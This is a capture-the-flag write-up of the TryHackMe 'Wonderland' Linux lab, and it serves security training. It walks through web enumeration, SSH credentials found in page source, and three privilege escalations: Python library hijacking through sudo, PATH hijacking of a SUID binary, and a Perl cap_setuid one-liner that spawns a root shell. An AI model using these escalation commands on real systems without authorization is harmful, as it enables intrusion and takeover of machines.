# Wonderland - TryHackMe

Linux machine (Ubuntu) running SSH and a static website written in Go. The path runs through
a hidden directory path spelled one letter at a time, SSH credentials for `alice` in the page
source, and three user switches with three different techniques: Python library hijacking
through sudo to `rabbit`, PATH hijacking on a SUID binary to `hatter`, and a Perl binary with
`cap_setuid` to `root`. The flags are swapped: `user.txt` is in `/root` and `root.txt` is in
`alice`'s home.

Target: `10.64.137.184`

---

## Reconnaissance

```bash
nmap -sV -sC -oN scan.txt 10.64.137.184
```

| Service | Port | Notes |
|---|---|---|
| SSH (OpenSSH 7.6p1 Ubuntu) | 22 | Access as `alice`, then `hatter` |
| HTTP (Golang net/http) | 80 | Page title "Follow the white rabbit." |

---

## Enumeration

### Web Application

```bash
gobuster dir -u http://10.64.137.184 -w /usr/share/dirb/wordlists/common.txt
```

```
/img
/index.html
/r
```

Scanning inside `/r` returns a single directory, `/a`. Repeating the scan one level at a time
gives `/b`, `/b`, `/i` and `/t`:

```bash
gobuster dir -u http://10.64.137.184/r -w /usr/share/dirb/wordlists/common.txt
gobuster dir -u http://10.64.137.184/r/a -w /usr/share/dirb/wordlists/common.txt
# ...one level at a time
```

The path spells `rabbit`, matching the page title. The source of
`http://10.64.137.184/r/a/b/b/i/t/` contains SSH credentials for `alice`.

---

## Initial Access

```bash
ssh alice@10.64.137.184
ls -la
```

`alice`'s home holds `root.txt` (`root:root`, mode `600`, not readable) and
`walrus_and_the_carpenter.py` (`root:root`, mode `644`). The script prints ten random lines
of a poem, using `import random`.

`/root` cannot be listed, but the user flag can be read with its exact path, because the
directory allows traversal without allowing reads:

```bash
cat /root/user.txt
```

---

## Privilege Escalation

### alice to rabbit

The SUID and SGID binaries are the standard ones and `/etc/crontab` only holds system
entries. `sudo -l`, run with `alice`'s SSH password, shows that `alice` can run
`/usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py` as `rabbit`.

Python puts the directory of the script it runs at the start of `sys.path`, so modules in
`/home/alice` are found before the standard library. The script imports `random`, and
`alice` can write to her own home, so a file called `random.py` there is imported instead of
the real module, with the privileges of `rabbit`:

```python
# /home/alice/random.py
import pty
pty.spawn("/bin/bash")
```

```bash
sudo -u rabbit /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py
```

Shell as `rabbit`.

### rabbit to hatter

`rabbit`'s home contains a binary owned by root with the SUID and SGID bits set:

```bash
ls -la /home/rabbit
```

```
-rwsr-sr-x 1 root root 16816 teaParty
```

```bash
file teaParty
```

```
setuid, setgid ELF 64-bit LSB shared object ... not stripped
```

Running it prints a welcome message with a date one hour ahead, waits for input and then
prints `Segmentation fault (core dumped)`. `strings` is not installed, so printable strings
are extracted with `grep`:

```bash
grep -a -o '[[:print:]]\{4,\}' teaParty
```

Among the results are the functions `setuid`, `setgid` and `system`, and the command passed
to `system()`:

```
/bin/echo -n 'Probably by ' && date --date='next hour' -R
```

`echo` is called with its absolute path, `date` is not. The shell started by `system()`
looks for `date` in the directories listed in `PATH`, which is controlled by whoever runs
the binary. A fake `date` in `/home/rabbit`, placed first in `PATH`:

```bash
echo '/bin/bash' > /home/rabbit/date
chmod +x /home/rabbit/date
export PATH=/home/rabbit:$PATH
./teaParty
```

```
Probably by hatter@wonderland:/home/rabbit$
```

The new shell runs as `hatter`. `id` shows `hatter` as the user but `rabbit` as the group:
the binary switches to `hatter`, not to root, even though it is owned by root.

### hatter

`hatter`'s home contains `/home/hatter/password.txt` with `hatter`'s password. Logging in
again with it gives a session with the correct user and groups:

```bash
su hatter
id
```

```
uid=1003(hatter) gid=1003(hatter) groups=1003(hatter)
```

The clean login is needed for the next step:

```bash
ls -l /usr/bin/perl
```

```
-rwxr-xr-- 2 root hatter 2097720 Nov 19  2018 /usr/bin/perl
```

Only root and the `hatter` group can execute Perl. The shell from `teaParty` still had
`rabbit` as its group, so it could not run it.

### hatter to root

`hatter` cannot use sudo, and the SUID and SGID binaries are standard. Capabilities are
checked next:

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/perl5.26.1 = cap_setuid+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/perl = cap_setuid+ep
```

`cap_setuid` lets Perl change its UID to 0 without a SUID bit, which is why it does not
appear in `find / -perm -4000`. The GTFOBins entry for Perl capabilities:

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'
whoami
```

The shell runs as `root`, and the root flag is in `/home/alice/root.txt`.

### Cleanup

Delete `/home/alice/random.py` and `/home/rabbit/date`.

---

## Key Takeaways

- The path `/r/a/b/b/i/t/` had to be found one directory per gobuster run, and its page
  source held `alice`'s SSH credentials.
- `alice`'s SSH password also worked for `sudo -l`, which exposed the Python script runnable
  as `rabbit`.
- The script imported `random` from a directory writable by `alice`, so a local `random.py`
  ran with `rabbit`'s privileges.
- `teaParty` called `date` without an absolute path through `system()`, so a fake `date` at
  the start of `PATH` gave a shell as `hatter`.
- Perl had `cap_setuid+ep`, which does not show up in a SUID search but is found with
  `getcap -r /`. It was executable only by the `hatter` group, so the shell from `teaParty`
  (group `rabbit`) had to be replaced by a clean login with `hatter`'s password.

---

## Disclaimer

This lab was completed in a controlled environment provided by TryHackMe. All actions were
performed strictly for educational purposes.
